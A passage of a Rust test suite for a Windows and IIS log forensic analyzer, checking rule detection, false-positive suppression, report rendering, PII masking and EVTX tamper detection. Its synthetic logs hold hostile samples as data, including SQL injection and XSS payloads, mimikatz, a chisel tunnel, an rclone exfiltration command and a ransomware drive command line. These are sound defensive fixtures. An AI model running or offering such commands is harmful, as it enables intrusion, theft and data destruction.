         2026-12-15 02:00:05 10.0.0.5 GET /catalog/Default.aspx itemId=10';declare%20@b%20cursor;select%20DB_NAME()%20union%20select%201-- 203.0.113.55 Mozilla/5.0 - 200 45\n",
    );
    for i in 0..5 {
        attack_log.push_str(&format!(
            "2026-12-15 02:01:0{i} 10.0.0.5 POST /uploads/hidden.aspx - 203.0.113.55 python-requests/2.31 - 200 18\n"
        ));
        attack_log.push_str(&format!(
            "2026-12-15 02:02:0{i} 10.0.0.5 GET /search.aspx id=1%27%20AND%20SLEEP(5)-- 203.0.113.55 Mozilla/5.0 - 200 5200\n"
        ));
    }
    let attack_path = dir.join("u_ex_true_attack.log");
    fs::write(&attack_path, &attack_log).map_err(|e| e.to_string())?;
    let attack_report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![attack_path],
        quiet: true,
        ..AnalyzeOptions::default()
    })?;
    assert_eq!(attack_report.verdict, BreachVerdict::LikelyCompromised);
    for expected in [
        "EXCH-WEBSHELL-004",
        "WEB-BEHAVIORAL-WEBSHELL-007",
        "WEB-BLIND-SQLI-TIMING-006",
        "OWASP-CRS-942100",
    ] {
        assert!(
            attack_report.rule_summaries.iter().any(|r| r.rule_id == expected),
            "true positive rule `{expected}` must still fire: {:?}",
            attack_report.rule_summaries.iter().map(|r| &r.rule_id).collect::<Vec<_>>()
        );
    }

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn cli_ui_disclaimer_alignment_and_zero_rust_jargon() -> Result<(), String> {
    use fdai_contracts::xlsx_workbook::WorkbookLocale;
    use fdai_log_win::cli_ui::{display_width, Palette};
    use fdai_log_win::text_reports::{render_markdown_report, render_terminal_summary_styled};
    use fdai_log_win::xlsx_report::{build_onprem_xlsx_spec, XlsxReportOptions};
    use fdai_log_win::CLI_USAGE;

    let dir = make_temp_dir("cli_ui_polish")?;
    let log_path = dir.join("u_ex_probe.log");
    let content = "\
#Software: Microsoft Internet Information Services 7.5\n\
#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status time-taken\n\
2026-12-15 01:00:00 10.0.0.5 GET /index.aspx - 198.51.100.10 Mozilla/5.0 200 12\n\
2026-12-15 01:00:05 10.0.0.5 GET /catalog/Default.aspx itemId=10';declare%20@b%20cursor;select%20DB_NAME()-- 203.0.113.40 Mozilla/5.0 302 25\n";
    fs::write(&log_path, content).map_err(|e| e.to_string())?;

    let report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![log_path],
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    assert!(!CLI_USAGE.contains("Pure-Rust"), "CLI_USAGE should not expose Pure-Rust jargon");
    assert!(CLI_USAGE.contains("reference only"), "CLI_USAGE must include reference notice");

    let pkg_ver = env!("CARGO_PKG_VERSION");
    assert_eq!(report.tool_version, pkg_ver);
    let banner = Palette::new(true).render_startup_banner(pkg_ver);
    assert!(!banner.contains("Pure-Rust"));
    assert!(banner.contains("참고용 안내"));
    assert!(banner.contains(&format!("fdai-log-win v{pkg_ver}")));

    for color in [false, true] {
        for loc in [WorkbookLocale::Ko, WorkbookLocale::En] {
            let summary = render_terminal_summary_styled(&report, loc, color);
            assert!(!summary.contains("Pure-Rust"));
            assert!(
                summary.contains("참고용") || summary.contains("Reference only"),
                "terminal summary must include reference-only notice"
            );
            for line in summary.lines() {
                if line.contains('╭') || line.contains('│') || line.contains('├') || line.contains('╰') {
                    assert_eq!(
                        display_width(line),
                        78,
                        "summary box row misaligned (color={color}, loc={loc:?}): {line}"
                    );
                }
            }
        }
    }

    let md = render_markdown_report(&report, WorkbookLocale::Ko);
    assert!(md.contains("참고용"));
    let spec = build_onprem_xlsx_spec(&report, &XlsxReportOptions::default())?;
    assert!(!spec.meta.subtitle.contains("Pure-Rust"));
    assert!(spec.summary.executive_narrative.contains("참고용"));

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn ontology_inference_win110_coverage_and_editorial_html_report_end_to_end() -> Result<(), String> {
    use fdai_contracts::xlsx_workbook::WorkbookLocale;
    use fdai_log_win::html_report::{render_onprem_html_report, HtmlReportOptions};
    use fdai_log_win::model::MaskScope;

    let dir = make_temp_dir("ontology_html_win110")?;

    // 1. Synthetic multi-pattern Windows + IIS + DB log covering extended 110 patterns + XSS payload + benign VS msbuild
    let win_xml = r#"<Events>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:00:00Z"/><Computer>APP-SRV-01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="NewProcessName">C:\Temp\GodPotato-NET4.exe</Data><Data Name="CommandLine">GodPotato-NET4.exe -cmd "cmd /c whoami"</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:01:00Z"/><Computer>APP-SRV-01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="NewProcessName">C:\Windows\System32\cmstp.exe</Data><Data Name="CommandLine">cmstp.exe /ni /s C:\Users\Public\bypass.inf</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:02:00Z"/><Computer>APP-SRV-01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="NewProcessName">C:\Windows\System32\appcmd.exe</Data><Data Name="CommandLine">appcmd.exe install module /name:EvilMod /image:C:\Users\Public\evil.dll</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>7045</EventID><TimeCreated SystemTime="2026-12-16T01:03:00Z"/><Computer>APP-SRV-01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="ImagePath">C:\Temp\RTCore64.sys</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:04:00Z"/><Computer>DC01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="NewProcessName">C:\Temp\m.exe</Data><Data Name="CommandLine">mimikatz.exe "privilege::debug" "misc::skeleton"</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:05:00Z"/><Computer>APP-SRV-01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="NewProcessName">C:\Temp\chisel.exe</Data><Data Name="CommandLine">chisel.exe client 203.0.113.88:443 R:3389:127.0.0.1:3389</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:06:00Z"/><Computer>APP-SRV-01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="NewProcessName">C:\Temp\r.exe</Data><Data Name="CommandLine">rclone.exe copy C:\Shares mega:exfil</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:07:00Z"/><Computer>APP-SRV-01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="NewProcessName">C:\Temp\d.exe</Data><Data Name="CommandLine">responder.py -I eth0 &amp;&amp; mitm6 -d corp.local</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:08:00Z"/><Computer>APP-SRV-01</Computer></System><EventData><Data Name="SubjectUserName">svc_web</Data><Data Name="NewProcessName">C:\Temp\w.exe</Data><Data Name="CommandLine">lockbit.exe \\.\PhysicalDrive0</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:09:00Z"/><Computer>SQL-01</Computer></System><EventData><Data Name="SubjectUserName">sa</Data><Data Name="NewProcessName">sqlcmd.exe</Data><Data Name="CommandLine">CREATE ASSEMBLY EvilClr FROM 0x4D5A WITH PERMISSION_SET = UNSAFE</Data></EventData></Event>
<Event><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="2026-12-16T01:10:00Z"/><Computer>BUILD-01</Computer></System><EventData><Data Name="SubjectUserName">buildbot</Data><Data Name="NewProcessName">C:\Program Files\Microsoft Visual Studio\2022\MSBuild\Current\Bin\MSBuild.exe</Data><Data Name="CommandLine">"C:\Program Files\Microsoft Visual Studio\2022\MSBuild\Current\Bin\MSBuild.exe" App.sln</Data></EventData></Event>
</Events>"#;
    let iis_log = "\
#Software: Microsoft Internet Information Services 10.0\n\
#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query c-ip cs(User-Agent) sc-status time-taken\n\
2026-12-16 00:59:00 10.0.0.5 POST /_layouts/15/ToolPane.aspx DisplayMode=Edit&x=<script>alert(1)</script> 203.0.113.88 Mozilla/5.0 200 35\n";

    let win_path = dir.join("win110.xml");
    let iis_path = dir.join("u_ex_sp.log");
    fs::write(&win_path, win_xml).map_err(|e| e.to_string())?;
    fs::write(&iis_path, iis_log).map_err(|e| e.to_string())?;

    let report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![win_path.clone(), iis_path.clone()],
        quiet: true,
        ..AnalyzeOptions::default()
    })?;

    for expected_rule in [
        "WEB-SHAREPOINT-EXPLOIT-001",
        "DB-MSSQL-CLR-AGENT-002",
        "WEB-IIS-MODULE-BACKDOOR-001",
        "WIN-LOLBIN-EXTENDED-001",
        "WIN-POTATO-PRIVESC-001",
        "WIN-BYOVD-PPL-BYPASS-001",
        "AD-SILVER-SKELETON-001",
        "NET-POISON-RESPONDER-MITM6-001",
        "NET-TUNNEL-EXFIL-EXT-001",
        "WIN-RANSOM-WIPER-MBR-001",
    ] {
        assert!(
            report.rule_summaries.iter().any(|r| r.rule_id == expected_rule),
            "expected win110 rule `{expected_rule}` to fire; got: {:?}",
            report.rule_summaries.iter().map(|r| &r.rule_id).collect::<Vec<_>>()
        );
    }
    // Benign Visual Studio build on BUILD-01 must NOT trigger WIN-LOLBIN-EXTENDED-001
    assert!(
        !report
            .findings
            .iter()
            .any(|f| f.host == "BUILD-01" && f.rule_id == "WIN-LOLBIN-EXTENDED-001"),
        "benign Visual Studio MSBuild must NOT false-positive"
    );

    // Verify Ontology Inference produced confirmed episodes, cross-layer inferences, graph, telemetry pillars, and P0 playbook
    let onto = &report.ontology_inference;
    assert!(onto.overall_risk_score >= 80, "risk score should be critical: {}", onto.overall_risk_score);
    assert!(onto.confirmed_intrusion_episodes >= 1);
    assert!(!onto.nodes.is_empty() && !onto.edges.is_empty());
    assert_eq!(onto.telemetry_pillars.len(), 6);
    assert!(onto.telemetry_completeness_pct > 0);
    assert!(onto.priority_remediations.iter().any(|p| p.priority == "P0"));

    // Verify standalone HTML report: top log/server overview, SVG diagrams, glossary, fast tooltips,
    // zero internal meta jargon, XSS safety, and PII masking.
    let html_raw = render_onprem_html_report(
        &report,
        &HtmlReportOptions {
            locale: WorkbookLocale::Ko,
            mask_scope: MaskScope::None,
            scope_label: None,
        },
    );
    assert!(html_raw.contains("Content-Security-Policy"));
    assert!(html_raw.contains("<svg viewBox=\"0 0 200 124\""));
    assert!(html_raw.contains("Attack Path Relationship Diagram"));
    assert!(html_raw.contains("Event Summary and Risk Drivers"));
    assert!(html_raw.contains("Kill-Chain Stage Heatmap"));
    assert!(html_raw.contains("Log Coverage Matrix"));
    assert!(html_raw.contains("id=\"overview\""));
    assert!(html_raw.contains("id=\"glossary\""));
    assert!(html_raw.contains("id=\"fdai-tooltip\""));
    assert!(html_raw.contains("data-tip="));
    assert!(html_raw.contains("play-progress-fill"));
    assert!(html_raw.contains("data-ep-filter=\"confirmed\""));
    assert!(html_raw.contains("참고용 안내"));
    assert!(html_raw.contains("STEP 01"));
    // Ensure internal meta jargon is never shown to end users in the HTML report
    for forbidden in ["Editorial", "에디토리얼", "온톨로지", "Ontology", "과탐", "오탐", "미탐"] {
        assert!(
            !html_raw.contains(forbidden),
            "HTML report must not expose internal meta jargon `{forbidden}`"
        );
    }
    assert!(
        !html_raw.contains("<script>alert(1)</script>"),
        "attacker XSS payload in log must be strictly escaped in HTML report"
    );
    for raw_placeholder in ["cross-layer", "AuditLog-Integrity", "ONTO-FN-", "보안 분석 단계"] {
        assert!(
            !html_raw.contains(raw_placeholder),
            "HTML report must not leak raw internal placeholder `{raw_placeholder}`"
        );
    }
    assert!(
        html_raw.contains("<code class=\"ic\">"),
        "inline markdown backticks must render as styled <code> chips in HTML report"
    );

    // Verify Excel workbook includes server overview, correlated incidents, and glossary sheets
    // without internal meta jargon in sheet names or titles, and with clean sequential tab numbering.
    let xlsx_spec = fdai_log_win::xlsx_report::build_onprem_xlsx_spec(
        &report,
        &fdai_log_win::xlsx_report::XlsxReportOptions::default(),
    )?;
    assert!(
        xlsx_spec.sheets.iter().any(|s| s.id == "server_overview"),
        "Excel workbook must include server-by-server overview sheet"
    );
    assert!(
        xlsx_spec.sheets.iter().any(|s| s.id == "security_glossary"),
        "Excel workbook must include security glossary & pattern guide sheet"
    );
    for (idx, sh) in xlsx_spec.sheets.iter().enumerate() {
        let expected_prefix = format!("{:02}_", idx + 1);
        assert!(
            sh.name.starts_with(&expected_prefix),
            "Excel sheet `{}` must start with sequential prefix `{expected_prefix}`",
            sh.name
        );
        for forbidden in ["Editorial", "온톨로지", "Ontology", "과탐", "오탐", "미탐"] {
            assert!(
                !sh.name.contains(forbidden) && !sh.title.contains(forbidden),
                "Excel sheet `{}` / `{}` must not contain `{forbidden}`",
                sh.name,
                sh.title
            );
        }
    }

    let html_masked = render_onprem_html_report(
        &report,
        &HtmlReportOptions {
            locale: WorkbookLocale::Ko,
            mask_scope: MaskScope::All,
            scope_label: None,
        },
    );
    assert!(!html_masked.contains("203.0.113.88"), "masked HTML must redact raw public IP");
    assert!(!html_masked.contains("svc_web"), "masked HTML must redact raw account");

    // Verify CLI `--report-xlsx` automatically creates sibling editorial `.html` report too
    let out_xlsx = dir.join("bundle.xlsx");
    run_cli(&[
        String::from("analyze"),
        win_path.display().to_string(),
        iis_path.display().to_string(),
        String::from("--report-xlsx"),
        out_xlsx.display().to_string(),
        String::from("--non-interactive"),
        String::from("--no-mask-pii"),
        String::from("--quiet"),
    ])?;
    assert!(out_xlsx.exists(), "Excel report must be created");
    assert!(out_xlsx.with_extension("html").exists(), "sibling editorial HTML report must be auto-created alongside Excel");

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

#[test]
fn devbox_and_three_round_fp_fn_hardening_regression() -> Result<(), String> {
    let dir = make_temp_dir("three_round_fp_fn")?;

    // 1. Benign Windows 11 DevBox / Workstation corpus (must produce 0 findings & 0 DC misclassification)
    let benign_xml = r#"<Events>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4662</EventID><TimeCreated SystemTime="2026-12-15T11:52:45.284Z"/><Channel>Security</Channel><Computer>CPC-DEVBOX-01</Computer></System><EventData><Data Name="SubjectUserSid">S-1-5-18</Data><Data Name="SubjectUserName">CPC-DEVBOX-01$</Data><Data Name="ObjectServer">WMI</Data><Data Name="ObjectType">WMI Namespace</Data><Data Name="ObjectName">root\CIMV2\Security\MicrosoftVolumeEncryption</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Kernel-Boot"/><EventID>25</EventID><TimeCreated SystemTime="2026-12-15T11:53:00.000Z"/><Channel>System</Channel><Computer>CPC-DEVBOX-01</Computer><Security UserID="S-1-5-18"/></System><EventData><Data Name="BootMenuPolicy">0</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4719</EventID><TimeCreated SystemTime="2026-12-15T12:21:01.846Z"/><Channel>Security</Channel><Computer>CPC-DEVBOX-01</Computer></System><EventData><Data Name="SubjectUserSid">S-1-5-18</Data><Data Name="SubjectUserName">CPC-DEVBOX-01$</Data><Data Name="SubcategoryGuid">{0cce921c-69ae-11d9-bed3-505054503030}</Data><Data Name="AuditPolicyChanges">%%8448, %%8450</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4719</EventID><TimeCreated SystemTime="2026-12-15T12:21:01.850Z"/><Channel>Security</Channel><Computer>CPC-DEVBOX-01</Computer></System><EventData><Data Name="SubjectUserSid">S-1-5-18</Data><Data Name="SubjectUserName">CPC-DEVBOX-01$</Data><Data Name="SubcategoryGuid">{0cce921c-69ae-11d9-bed3-505054503030}</Data><Data Name="AuditPolicyChanges">%%8449, %%8451</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4702</EventID><TimeCreated SystemTime="2026-12-15T12:22:00.000Z"/><Channel>Security</Channel><Computer>CPC-DEVBOX-01</Computer></System><EventData><Data Name="SubjectUserName">CPC-DEVBOX-01$</Data><Data Name="TaskName">\Microsoft\Windows\SoftwareProtectionPlatform\SvcRestartTask</Data><Data Name="TaskContentNew">&lt;Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"&gt;&lt;Actions&gt;&lt;Exec&gt;&lt;Command&gt;sc.exe&lt;/Command&gt;&lt;Arguments&gt;start sppsvc&lt;/Arguments&gt;&lt;/Exec&gt;&lt;/Actions&gt;&lt;/Task&gt;</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Service Control Manager"/><EventID>7040</EventID><TimeCreated SystemTime="2026-12-15T12:23:00.000Z"/><Channel>System</Channel><Computer>CPC-DEVBOX-01</Computer><Security UserID="S-1-5-18"/></System><EventData><Data Name="param1">WSL Service</Data><Data Name="param2">auto start</Data><Data Name="param3">disabled</Data><Data Name="param4">WSLService</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Service Control Manager"/><EventID>7040</EventID><TimeCreated SystemTime="2026-12-15T12:23:05.000Z"/><Channel>System</Channel><Computer>CPC-DEVBOX-01</Computer><Security UserID="S-1-5-18"/></System><EventData><Data Name="param1">Microsoft Defender Antivirus Service</Data><Data Name="param2">disabled</Data><Data Name="param3">auto start</Data><Data Name="param4">WinDefend</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>5145</EventID><TimeCreated SystemTime="2026-12-15T12:24:00.000Z"/><Channel>Security</Channel><Computer>CPC-DEVBOX-01</Computer></System><EventData><Data Name="SubjectUserName">alice</Data><Data Name="IpAddress">10.0.0.15</Data><Data Name="ShareName">\\*\IPC$</Data><Data Name="RelativeTargetName">netlogon</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Application"/><EventID>1000</EventID><TimeCreated SystemTime="2026-12-15T12:25:00.000Z"/><Channel>Application</Channel><Computer>CPC-DEVBOX-01</Computer></System><EventData><Data Name="Message">Status update received from program launcher successfully</Data></EventData></Event>
</Events>"#;
    let benign_path = dir.join("benign_devbox.xml");
    fs::write(&benign_path, benign_xml).map_err(|e| e.to_string())?;

    let benign_report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![benign_path],
        quiet: true,
        ..AnalyzeOptions::default()
    })?;
    assert_eq!(
        benign_report.total_findings, 0,
        "benign DevBox events must produce 0 FP; got: {:?}",
        benign_report.findings.iter().map(|f| (&f.rule_id, &f.event_or_status)).collect::<Vec<_>>()
    );
    assert!(
        benign_report.ad_stats.inferred_dc_hosts.is_empty(),
        "WMI Event 4662 must NOT classify workstation as AD DC: {:?}",
        benign_report.ad_stats.inferred_dc_hosts
    );

    // 2. True-positive attack corpus (must STILL catch every genuine attack with 0 FN)
    let mut cred_burst = String::new();
    for i in 0..16 {
        cred_burst.push_str(&format!(
            r#"<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>5379</EventID><TimeCreated SystemTime="2026-12-15T13:00:{i:02}.000Z"/><Channel>Security</Channel><Computer>SRV-APP01</Computer></System><EventData><Data Name="SubjectUserSid">S-1-5-21-1001</Data><Data Name="SubjectUserName">evil_user</Data><Data Name="TargetName">TERMSRV/10.0.0.{}</Data><Data Name="CountOfCredentialsReturned">1</Data><Data Name="ReturnCode">0</Data></EventData></Event>"#,
            10 + (i % 6)
        ));
    }
    let attack_xml = format!(
        r#"<Events>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4719</EventID><TimeCreated SystemTime="2026-12-15T13:01:00.000Z"/><Channel>Security</Channel><Computer>SRV-APP01</Computer></System><EventData><Data Name="SubjectUserSid">S-1-5-21-1001</Data><Data Name="SubjectUserName">evil_admin</Data><Data Name="SubcategoryGuid">{{0cce921c-69ae-11d9-bed3-505054503030}}</Data><Data Name="AuditPolicyChanges">%%8448, %%8450</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Service Control Manager"/><EventID>7040</EventID><TimeCreated SystemTime="2026-12-15T13:02:00.000Z"/><Channel>System</Channel><Computer>SRV-APP01</Computer><Security UserID="S-1-5-18"/></System><EventData><Data Name="param1">Windows Defender Antivirus Service</Data><Data Name="param2">auto start</Data><Data Name="param3">disabled</Data><Data Name="param4">WinDefend</Data></EventData></Event>
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4698</EventID><TimeCreated SystemTime="2026-12-15T13:03:00.000Z"/><Channel>Security</Channel><Computer>SRV-APP01</Computer></System><EventData><Data Name="SubjectUserName">evil_admin</Data><Data Name="TaskName">\Updater</Data><Data Name="TaskContent">&lt;Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"&gt;&lt;Actions&gt;&lt;Exec&gt;&lt;Command&gt;powershell.exe&lt;/Command&gt;&lt;Arguments&gt;-enc JABjAD0AbgBlAHcA&lt;/Arguments&gt;&lt;/Exec&gt;&lt;/Actions&gt;&lt;/Task&gt;</Data></EventData></Event>
{cred_burst}
</Events>"#
    );
    let attack_path = dir.join("genuine_attacks.xml");
    fs::write(&attack_path, attack_xml).map_err(|e| e.to_string())?;

    let attack_report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![attack_path],
        quiet: true,
        ..AnalyzeOptions::default()
    })?;
    let hit_rules: std::collections::BTreeSet<&str> = attack_report
        .findings
        .iter()
        .map(|f| f.rule_id.as_str())
        .collect();
    for expected in ["WIN-LOG-CLEAR-001", "WIN-SVC-TAMPER-013", "WIN-SCHTASK-003", "AD-CREDMGR-018"] {
        assert!(
            hit_rules.contains(expected),
            "genuine attack must still trigger `{expected}`; got: {:?}",
            hit_rules
        );
    }
    assert!(
        !attack_report
            .extracted_iocs
            .iter()
            .any(|i| i.ioc_type == "ACCOUNT" && i.value.eq_ignore_ascii_case("S-1-5-18")),
        "built-in SYSTEM SID S-1-5-18 must NEVER appear as a lockable ACCOUNT IoC"
    );

    let _ = fs::remove_dir_all(&dir);
    Ok(())
}

fn simple_b64_encode(bytes: &[u8]) -> String {
    const TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in bytes.chunks(3) {
        let b0 = chunk[0];
        let b1 = *chunk.get(1).unwrap_or(&0);
        let b2 = *chunk.get(2).unwrap_or(&0);
        out.push(TABLE[(b0 >> 2) as usize] as char);
        out.push(TABLE[(((b0 & 3) << 4) | (b1 >> 4)) as usize] as char);
        if chunk.len() > 1 {
            out.push(TABLE[(((b1 & 0xf) << 2) | (b2 >> 6)) as usize] as char);
        } else {
            out.push('=');
        }
        if chunk.len() > 2 {
            out.push(TABLE[(b2 & 0x3f) as usize] as char);
        } else {
            out.push('=');
        }
    }
    out
}

/// Stamp chunk-header record ids and valid CRC32 checksums onto a synthetic single-chunk `.evtx`.
fn seal_chunk(evtx: &mut [u8], first_id: u64, last_id: u64) {
    seal_file_header(evtx);
    let chunk = &mut evtx[EVTX_FILE_HEADER_SIZE..];
    chunk[24..32].copy_from_slice(&first_id.to_le_bytes());
    chunk[32..40].copy_from_slice(&last_id.to_le_bytes());
    let free = u32::from_le_bytes([chunk[48], chunk[49], chunk[50], chunk[51]]) as usize;
    let mut data = flate2::Crc::new();
    data.update(&chunk[EVTX_CHUNK_HEADER_SIZE..free]);
    chunk[52..56].copy_from_slice(&data.sum().to_le_bytes());
    let mut header = flate2::Crc::new();
    header.update(&chunk[..120]);
    header.update(&chunk[128..EVTX_CHUNK_HEADER_SIZE]);
    chunk[124..128].copy_from_slice(&header.sum().to_le_bytes());
}

fn seal_file_header(evtx: &mut [u8]) {
    let mut crc = flate2::Crc::new();
    crc.update(&evtx[..120]);
    evtx[124..128].copy_from_slice(&crc.sum().to_le_bytes());
}

type SecurityEvent = (u64, i64, u32, &'static str, &'static str, &'static str, &'static [(&'static str, &'static str)]);

fn security_events(ids: &[u64]) -> Vec<SecurityEvent> {
    const DATA: &[(&str, &str)] = &[("TargetUserName", "alice"), ("IpAddress", "10.1.1.5")];
    ids.iter()
        .map(|&id| {
            (
                id,
                1_765_800_000_000 + id as i64 * 1000,
                4624,
                "Security",
                "Microsoft-Windows-Security-Auditing",
                "SRV1",
                DATA,
            )
        })
        .collect()
}

fn analyze_evtx(label: &str, bytes: &[u8]) -> Result<fdai_log_win::model::OnPremAnalysisReport, String> {
    let dir = make_temp_dir(label)?;
    let path = dir.join("Security.evtx");
    fs::write(&path, bytes).map_err(|e| e.to_string())?;
    let report = run_onprem_analysis(&AnalyzeOptions {
        inputs: vec![path],
        max_timeline_rows: 100,
        quiet: true,
        ..AnalyzeOptions::default()
    })?;
    let _ = fs::remove_dir_all(&dir);
    Ok(report)
}

#[test]
fn intact_evtx_is_sufficient_and_bit_flipped_chunk_is_reported_as_tampered() -> Result<(), String> {
    use fdai_log_win::integrity::EvidenceSufficiency;
    let mut intact = build_synthetic_evtx(&security_events(&[1, 2, 3]));
    seal_chunk(&mut intact, 1, 3);
    let ok = analyze_evtx("evtx-intact", &intact)?;
    let structural: Vec<_> = ok
        .evidence_integrity
        .issues
        .iter()
        .filter(|i| i.issue_id != "INT-COVERAGE" && i.issue_id != "INT-AUDIT-PROC")
        .collect();
    assert!(structural.is_empty(), "{structural:?}");
    assert!(ok.evidence_integrity.issues.iter().any(|i| i.issue_id == "INT-AUDIT-PROC" && i.severity == fdai_log_win::model::Severity::Low));
    // A lone Security log is structurally intact but covers one of six layers.
    assert_eq!(ok.evidence_integrity.level, EvidenceSufficiency::Degraded);
    assert!(ok.evidence_integrity.coverage_pct < 50);
    assert_eq!(ok.evidence_integrity.records_lost, 0);

    let mut tampered = intact.clone();
    // Flip a byte inside the first record's BinXML payload without re-sealing the checksums.
    tampered[EVTX_FILE_HEADER_SIZE + EVTX_CHUNK_HEADER_SIZE + 40] ^= 0x01;
    let bad = analyze_evtx("evtx-tampered", &tampered)?;
    assert!(
        bad.evidence_integrity.issues.iter().any(|i| i.issue_id == "INT-EVTX-CRC"),
        "{:?}",
        bad.evidence_integrity.issues
    );
    assert_ne!(bad.evidence_integrity.level, EvidenceSufficiency::Sufficient);
    Ok(())
}

#[test]
fn evtx_dirty_flag_cannot_hide_corruption_or_missing_checksums() -> Result<(), String> {
    use fdai_log_win::evtx_parser::stream_evtx_reader;
    let mut intact = build_synthetic_evtx(&security_events(&[1, 2, 3]));
    seal_chunk(&mut intact, 1, 3);
    let mut tampered = intact.clone();
    tampered[120] = 1;
    assert_eq!(tampered[124..128], intact[124..128]);
    tampered[EVTX_FILE_HEADER_SIZE + EVTX_CHUNK_HEADER_SIZE + 40] ^= 1;
    let mut events = Vec::new();
    let stats = stream_evtx_reader(&mut tampered.as_slice(), "dirty.evtx", |e| events.push(e))?;
    assert!(stats.integrity.file_dirty);
    assert!(!stats.integrity.file_header_crc_failure);
    assert!(stats.integrity.crc_stale_in_dirty_file > 0);
    assert_eq!(stats.integrity.data_crc_failures, 0);
    let report = analyze_evtx("evtx-dirty-tampered", &tampered)?;
    assert!(report.evidence_integrity.issues.iter().any(|i| i.issue_id == "INT-EVTX-STALE" && i.severity == Severity::Medium));
    assert_eq!(report.evidence_integrity.evtx_files_with_defects, 1);

    let mut absent = intact;
    absent[EVTX_FILE_HEADER_SIZE + 52..EVTX_FILE_HEADER_SIZE + 56].fill(0);
    absent[EVTX_FILE_HEADER_SIZE + 124..EVTX_FILE_HEADER_SIZE + 128].fill(0);
    let report = analyze_evtx("evtx-absent-crc", &absent)?;
    assert!(report.evidence_integrity.issues.iter().any(|i| i.issue_id == "INT-EVTX-NOCRC" && i.severity == Severity::Medium));
    assert_eq!(report.evidence_integrity.evtx_files_with_defects, 1);
    Ok(())
}

#[test]
fn evtx_file_header_checksum_detects_deleted_last_chunk_and_absent_header_crc() -> Result<(), String> {
    use fdai_log_win::evtx_parser::stream_evtx_reader;
    let mut first = build_synthetic_evtx(&security_events(&[1, 2, 3]));
    seal_chunk(&mut first, 1, 3);
    let mut second = build_synthetic_evtx(&security_events(&[4, 5, 6]));
    seal_chunk(&mut second, 4, 6);
    let mut intact = first;
    intact.extend_from_slice(&second[EVTX_FILE_HEADER_SIZE..]);
    intact[42..44].copy_from_slice(&2u16.to_le_bytes());
